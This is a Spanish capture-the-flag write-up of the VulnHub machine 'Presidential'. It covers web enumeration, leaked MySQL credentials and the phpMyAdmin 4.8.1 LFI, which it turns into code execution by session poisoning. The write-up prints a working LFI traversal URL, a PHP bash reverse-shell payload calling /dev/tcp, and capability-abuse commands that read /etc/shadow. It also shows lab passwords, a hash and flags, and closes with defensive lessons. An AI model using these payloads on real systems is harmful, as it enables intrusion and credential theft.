# Presidential — VulnHub

<img src="../../img/writeups/vulnhub-presidential.svg" width="100%" alt="Presidential">

**Dificultad:** Media/Difícil | **SO:** Linux (CentOS) | **Fecha:** 07/12/2026 | **Autor:** krinoxx | **Plataforma:** [VulnHub](https://www.vulnhub.com/entry/presidential-1,500/)

Máquina ambientada en un sitio de registro electoral ("Ontario Election Services"). La cadena arranca con enumeración web clásica (gobuster con extensiones), un **backup de configuración** (`config.php.bak`) que filtra credenciales de MySQL, acceso a **phpMyAdmin 4.8.1** y una **LFI (CVE-2018-12613)** que se usa dos veces: primero para leer ficheros del sistema y luego para convertir la LFI en **RCE envenenando la sesión de PHP** con un payload inyectado desde el propio phpMyAdmin. Ya con shell como `apache`, una base de datos con un hash de contraseña y John the Ripper dan acceso SSH como `admin`, y una capability mal puesta en un binario (`tarS` con `cap_dac_read_search`) permite leer `/etc/shadow` y una clave SSH que termina en acceso root.

## Índice

- [Reconocimiento](#reconocimiento)
- [Enumeración web](#enumeración-web)
- [Acceso inicial](#acceso-inicial)
- [Escalada de privilegios](#escalada-de-privilegios)
- [Lecciones aprendidas](#lecciones-aprendidas)

## Reconocimiento

Descubrimiento del host en la red local con `arp-scan`, localizando la máquina en `192.168.1.46`.

<img src="capturas/01-arp-scan.png" width="100%">

#### Captura 01 — Descubrimiento del host con arp-scan

Confirmación de conectividad con un ping (`ttl=64`, típico de Linux):

<img src="capturas/02-ping.png" width="100%">

#### Captura 02 — Ping al objetivo

Comprobación del sistema operativo con un script propio (`whichSystem.py`) basado en el TTL:

<img src="capturas/03-whichsystem.png" width="100%">

#### Captura 03 — Confirmación de sistema Linux por TTL

Escaneo rápido de todos los puertos con `nmap -p- --open`, que revela dos puertos abiertos: **80/tcp** y **2082/tcp**.

```bash
nmap -p- --open -sS --min-rate 5000 -vv -n -Pn 192.168.1.46 -oG allPorts
```

<img src="capturas/04-nmap-rapido.png" width="100%">

#### Captura 04 — Escaneo rápido de puertos: 80 y 2082 abiertos

Extracción de los puertos abiertos con una utilidad propia (`extractPorts`) para pasarlos directamente al siguiente escaneo:

<img src="capturas/05-extractports.png" width="100%">

#### Captura 05 — Extracción de puertos abiertos (80, 2082)

Escaneo dirigido con detección de servicios y versiones sobre esos dos puertos:

```bash
nmap -sCV -p80,2082 -oN targeted 192.168.1.46
```

El 80 sirve **Apache httpd 2.4.6 (CentOS) con PHP/5.5.38**, con el título *"Ontario Election Services » Vote Now!"*, y el 2082 es **OpenSSH 7.4**.

<img src="capturas/06-nmap-servicios.png" width="100%">

#### Captura 06 — nmap: Apache 2.4.6/PHP 5.5.38 en CentOS y OpenSSH 7.4 en el puerto 2082

`whatweb` confirma el stack y revela dos correos de contacto, uno de ellos apuntando a un dominio interno: `contact@votenow.loca` (truncado, en realidad `votenow.local`).

```bash
whatweb http://192.168.1.46
```

<img src="capturas/07-whatweb.png" width="100%">

#### Captura 07 — whatweb: Apache/CentOS, PHP 5.5.38, pista del dominio votenow.local

Se añade el dominio al `/etc/hosts` local, junto con un subdominio que aparecerá más adelante (`datasafe.votenow.local`, deducido/confirmado durante la enumeración):

<img src="capturas/08-hosts.png" width="100%">

#### Captura 08 — /etc/hosts con votenow.local y datasafe.votenow.local

```bash
ping -c 1 votenow.local
```

<img src="capturas/09-ping-votenow.png" width="100%">

#### Captura 09 — Resolución y ping a votenow.local

## Enumeración web

`nmap --script http-enum` detecta un listado de directorio potencialmente interesante en `/icons/`:

<img src="capturas/10-http-enum.png" width="100%">

#### Captura 10 — http-enum: /icons/ con listado de directorio

La web principal es el sitio de la elección presidencial, sin funcionalidad visible más allá de información estática:

<img src="capturas/11-web-presidential.png" width="100%">

#### Captura 11 — Sitio web "Presidential Election"

Revisando a mano los directorios con listado abierto (`/icons/` y `/assets/`):

<img src="capturas/12-index-icons.png" width="100%">

#### Captura 12 — Index of /icons

<img src="capturas/13-index-assets.png" width="100%">

#### Captura 13 — Index of /assets

Un primer `gobuster` por directorios confirma `/assets/`:

```bash
gobuster dir -u http://192.168.1.46/ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -t 20
```

<img src="capturas/14-gobuster-assets.png" width="100%">

#### Captura 14 — gobuster: directorio assets

Repitiendo con `--add-slash` aparece además `/cgi-bin/` (403):

<img src="capturas/15-gobuster-addslash.png" width="100%">

#### Captura 15 — gobuster con --add-slash: cgi-bin e icons

Se prueba acceso directo a **phpMyAdmin** en el subdominio `datasafe.votenow.local`, que pide login:

<img src="capturas/16-phpmyadmin-login.png" width="100%">

#### Captura 16 — Formulario de login de phpMyAdmin en datasafe.votenow.local

El login sin contraseña con `root` es rechazado por configuración:

<img src="capturas/17-phpmyadmin-sinpass.png" width="100%">

#### Captura 17 — Login sin contraseña rechazado

Probando `root` con una contraseña cualquiera, el acceso también falla (`Access denied`):

<img src="capturas/18-phpmyadmin-rootfail.png" width="100%">

#### Captura 18 — Intento fallido con root y contraseña

Para encontrar credenciales, se vuelve a lanzar `gobuster` buscando ficheros PHP, localizando un `config.php` de tamaño 0:

```bash
gobuster dir -u http://192.168.1.46/ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -t 20 -x php
```

<img src="capturas/19-gobuster-configphp.png" width="100%">

#### Captura 19 — gobuster -x php: aparece config.php (vacío en la respuesta)

Ampliando las extensiones a backups (`php.bak`, `bak`, `tar`, `txt`, `html`) aparece **config.php.bak**, con contenido:

```bash
gobuster dir -u http://192.168.1.46/ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -t 20 -x php,txt,html,php.bak,bak,tar
```

<img src="capturas/20-gobuster-bak.png" width="100%">

#### Captura 20 — gobuster: config.php.bak encontrado

El backup contiene las credenciales de la base de datos en texto plano:

```php
$dbUser = "votebox";
$dbPass = "casoj3FFASPsbyoRP";
$dbHost = "localhost";
$dbname = "votebox";
```

<img src="capturas/21-configphpbak.png" width="100%">

#### Captura 21 — config.php.bak filtra usuario/contraseña de MySQL (votebox)

## Acceso inicial

Con esas credenciales se consigue entrar en **phpMyAdmin** como el usuario `votebox`:

<img src="capturas/22-phpmyadmin-votebox.png" width="100%">

#### Captura 22 — Login correcto en phpMyAdmin con votebox

Ya autenticado, el panel muestra las bases de datos `information_schema` y `votebox`, y en la esquina del servidor se confirma la versión: **phpMyAdmin 4.8.1**.

<img src="capturas/23-phpmyadmin-dashboard.png" width="100%">

#### Captura 23 — Dashboard de phpMyAdmin 4.8.1 (usuario votebox@localhost)

En paralelo se probó la enumeración de usuarios SSH por **CVE-2018-15473** (OpenSSH < 7.7) contra el puerto 2082:

<img src="capturas/24-searchsploit-ssh-enum.png" width="100%">

#### Captura 24 — searchsploit: OpenSSH User Enumeration (CVE-2018-15473)

```bash
searchsploit -m linux/remote/45939.py
```

<img src="capturas/25-searchsploit-copia.png" width="100%">

#### Captura 25 — Copia del exploit de enumeración de usuarios

El script requiere Python 2, que no estaba disponible directamente como `python2.7`:

<img src="capturas/26-python-fail.png" width="100%">

#### Captura 26 — Error: python2.7 no encontrado

Tras editar el script (puerto por defecto 2082) y ejecutarlo contra varios nombres de usuario (`root`, `roots`, `rasdadadoots`, `nada`), **todos** se marcaban como "válidos" por igual, lo que indica que el resultado no era fiable en esta máquina — se descartó esta vía y se continuó por phpMyAdmin.

<img src="capturas/27-script-editado.png" width="100%">

#### Captura 27 — Script de enumeración SSH editado (puerto 2082)

<img src="capturas/28-enum-resultados.png" width="100%">

#### Captura 28 — Resultados no fiables: cualquier usuario se marca como válido

Con la versión de phpMyAdmin confirmada (4.8.1), se busca el exploit correspondiente: hay LFI autenticada y RCE.

```bash
searchsploit phpmyadmin 4.8.1
```

<img src="capturas/29-searchsploit-phpmyadmin.png" width="100%">

#### Captura 29 — searchsploit: phpMyAdmin 4.8.1 LFI/RCE

Se explota la **LFI (CVE-2018-12613)** sobre `index.php?target=db_sql.php%253f/../../../../../../../etc/passwd`, usando el parámetro `target` del propio phpMyAdmin para leer ficheros arbitrarios del sistema. La respuesta confirma la lectura de `/etc/passwd`, con un usuario `admin` con home `/home/admin` y shell `/bin/bash`.

<img src="capturas/30-lfi-etcpasswd.png" width="100%">

#### Captura 30 — LFI (CVE-2018-12613) en phpMyAdmin: lectura de /etc/passwd

Repitiendo la técnica contra `/proc/net/tcp` se obtiene la tabla de conexiones TCP del sistema en bruto:

<img src="capturas/31-lfi-proctcp-viewsource.png" width="100%">

#### Captura 31 — LFI sobre /proc/net/tcp (view-source)

<img src="capturas/32-lfi-proctcp-zoom.png" width="100%">

#### Captura 32 — Contenido de /proc/net/tcp (puertos en hexadecimal)

Decodificando esos puertos hexadecimales se confirman los servicios activos en el sistema, incluyendo un **MySQL en el 3306 solo accesible en local** (no visible en el escaneo nmap externo):

```bash
for port in $(cat data | awk '{print $2}' | awk '{print $2}' FS=":" | sort -u); do echo "[+] Port $port -> $((0x$port))"; done
```

<img src="capturas/33-puertos-decodificados.png" width="100%">

#### Captura 33 — Puertos internos decodificados: 80, 2082 y 3306 (MySQL local)

Para convertir la LFI en ejecución de código se usa la técnica de **envenenamiento de sesión PHP**: primero se localiza, con las herramientas de desarrollador del navegador, la cookie de sesión de phpMyAdmin (`phpMyAd...` → id de sesión).

<img src="capturas/34-phpmyadmin-cookie.png" width="100%">

#### Captura 34 — Cookie de sesión de phpMyAdmin obtenida con las DevTools

Con ese id de sesión se apunta la LFI al propio fichero de sesión de PHP en el servidor (`/var/lib/php/session/sess_<id>`):

<img src="capturas/35-lfi-sesion-url.png" width="100%">

#### Captura 35 — LFI apuntando al fichero de sesión PHP en el servidor

Se levanta un listener para recibir la reverse shell:

```bash
nc -nlvp 443
```

<img src="capturas/36-nc-listener.png" width="100%">

#### Captura 36 — Listener nc a la espera en el puerto 443

Desde el cuadro de consulta SQL de phpMyAdmin se ejecuta una consulta cuyo texto (una llamada a `system()` con una reverse shell en PHP) queda guardado dentro del propio fichero de sesión, "envenenándolo":

```sql
select '<?php system("bash -i >& /dev/tcp/192.168.1.172/443 0>&1"); ?>'
```

<img src="capturas/37-payload-sql-sesion.png" width="100%">

#### Captura 37 — Payload PHP inyectado en la sesión vía consulta SQL

Volviendo a visitar la URL de la LFI sobre el fichero de sesión ya envenenado, PHP interpreta su contenido como código y ejecuta el payload:

<img src="capturas/38-url-autocompletado.png" width="100%">

#### Captura 38 — Petición a la LFI sobre la sesión envenenada (dispara el RCE)

En el listener cae una shell como el usuario `apache`:

<img src="capturas/39-reverse-shell.png" width="100%">

#### Captura 39 — Reverse shell recibida como apache

Se estabiliza la TTY con la técnica habitual (`script`/`stty`):

```bash
script /dev/null -c bash
# Ctrl+Z
stty raw -echo; fg
```

<img src="capturas/40-tty-script.png" width="100%">

#### Captura 40 — Estabilización de la TTY

```bash
export TERM=xterm
export SHELL=bash
stty rows 38 columns 171
```

<img src="capturas/41-tty-env.png" width="100%">

#### Captura 41 — Variables de entorno y tamaño de terminal ajustados

## Escalada de privilegios

Buscando otros ficheros de configuración en el sistema, dentro del propio phpMyAdmin instalado:

```bash
find \-name \*config\* 2>/dev/null | grep "php$"
```

<img src="capturas/42-find-config.png" width="100%">

#### Captura 42 — Búsqueda de ficheros de configuración en phpMyAdmin

En `/home` hay un directorio `admin` al que `apache` no tiene acceso directo (`drwx------`):

<img src="capturas/43-home-admin.png" width="100%">

#### Captura 43 — /home/admin inaccesible para apache

Con las credenciales de `votebox` se entra por línea de comandos en MySQL y se consulta la tabla `users` de la base de datos `votebox`, que contiene un hash **bcrypt** del usuario `admin`:

```sql
mysql -u votebox -p
use votebox;
select * from users;
```

<img src="capturas/44-mysql-users.png" width="100%">

#### Captura 44 — Hash bcrypt del usuario admin extraído de la tabla users

<img src="capturas/45-hash-zoom.png" width="100%">

#### Captura 45 — Hash completo: `$2y$12$d/nOEjKNgk/epF2BeAFaMu8hW4ae3JJk8ITyh48q97awT/G7eQ11i`

Se lanza John the Ripper con `rockyou.txt` contra el hash:

```bash
john -w:/usr/share/wordlists/rockyou.txt hash
```

<img src="capturas/46-john-crack.png" width="100%">

#### Captura 46 — John detecta el hash como bcrypt y empieza a crackear

La contraseña obtenida es **`Stella`**.

<img src="capturas/47-hash-crackeado.png" width="100%">

#### Captura 47 — Contraseña crackeada: Stella

Con `admin`/`Stella` se accede (SSH al puerto 2082) y se recoge la primera flag de usuario:

```bash
cat user.txt
# 663ba6a402a57536772c6118e8181570
```

<img src="capturas/48-ssh-admin-flag.png" width="100%">

#### Captura 48 — Acceso como admin y flag de usuario

Revisando binarios SUID no aparece nada fuera de lo habitual:

```bash
find / -perm -4000 2>/dev/null
```

<img src="capturas/49-suid-find.png" width="100%">

#### Captura 49 — Listado de binarios SUID (nada anómalo)

Pero revisando **capabilities** de Linux con `getcap`, aparece un binario no estándar, **`tarS`**, con la capability **`cap_dac_read_search+ep`**: permite saltarse los permisos de lectura de cualquier fichero del sistema.

```bash
getcap -r / 2>/dev/null
```

<img src="capturas/50-getcap.png" width="100%">

#### Captura 50 — tarS con cap_dac_read_search: puede leer cualquier fichero

Usando `tarS` para empaquetar `/etc/shadow` (que `admin` no puede leer directamente) y extrayéndolo después con permisos de lectura normales, se consigue leer el fichero completo, incluyendo los hashes de `root` y `admin`:

```bash
tarS -cvf shadow.tar /etc/shadow
tar -xf shadow.tar
cd etc/
chmod 777 shadow
cat shadow
```

<img src="capturas/51-shadow-tar.png" width="100%">

#### Captura 51 — Lectura de /etc/shadow abusando de la capability de tarS

En el directorio `.ssh` del usuario `admin` hay una clave privada RSA (`id_rsa`):

<img src="capturas/52-id-rsa.png" width="100%">

#### Captura 52 — Clave privada RSA encontrada en ~/.ssh

Usando esa clave para conectar por SSH como **root** a localhost (puerto 2082), el acceso se concede directamente, obteniendo la flag final:

```bash
ssh -i id_rsa root@localhost -p 2082
whoami
# root
cat root-final-flag.txt
# Congratulations on getting root.
```

<img src="capturas/53-ssh-root-flag.png" width="100%">

#### Captura 53 — Shell como root y flag final

## Lecciones aprendidas

### Desde el punto de vista del atacante

- Los backups de configuración (`.bak`, `.old`, `.tar`) dejados junto a los ficheros originales son una fuente habitual de credenciales en texto plano; `gobuster` con varias extensiones de backup suele encontrarlos.
- Confirmar siempre la versión exacta de un panel expuesto (phpMyAdmin, en este caso) antes de descartar exploits conocidos: la versión 4.8.1 tenía una LFI pública (CVE-2018-12613) que no requería privilegios de administrador para usarse como lectura arbitraria de ficheros.
- Una LFI sin subida de archivos no es un callejón sin salida: apuntarla al propio fichero de sesión de PHP e "envenenarlo" desde cualquier funcionalidad que refleje datos de entrada (aquí, una consulta SQL en phpMyAdmin) convierte la lectura arbitraria en ejecución de código.
- Herramientas de pruebas de enumeración de usuarios (como el script de CVE-2018-15473) pueden dar falsos positivos sistemáticos; conviene validar con varios nombres de control (usuarios claramente inexistentes) antes de confiar en el resultado.
- Las capabilities de Linux (`getcap`) son un vector de escalada tan válido como los SUID y a menudo se pasan por alto: un binario con `cap_dac_read_search` permite leer cualquier fichero del sistema, incluido `/etc/shadow` o claves SSH privadas de otros usuarios.

### Desde el punto de vista del defensor

- No dejar nunca backups (`.bak`, `~`, `.old`) de ficheros de configuración accesibles desde el webroot; si hace falta guardarlos, fuera del directorio servido por el servidor web.
- Mantener phpMyAdmin (y cualquier panel de administración) actualizado y, si es posible, no exponerlo directamente a la red sin una capa adicional de autenticación (VPN, IP allowlisting).
- Restringir los permisos de lectura de los ficheros de sesión de PHP (`session.save_path`) al propio usuario del servidor web, y considerar `session.cookie_httponly`/almacenamiento de sesiones fuera del sistema de ficheros (Redis, por ejemplo) para dificultar este tipo de ataque.
- Nunca reutilizar contraseñas de diccionario (`Stella`) ni almacenarlas sin un coste de cómputo adecuado; aquí bcrypt ayudó a ralentizar el ataque, pero no sustituye a una contraseña fuerte.
- Auditar periódicamente las capabilities asignadas a binarios (`getcap -r /`) igual que se audita el bit SUID: una capability mal puesta en un binario personalizado puede equivaler a dar acceso de root a cualquier usuario del sistema.

*Writeup educativo en entorno controlado.*
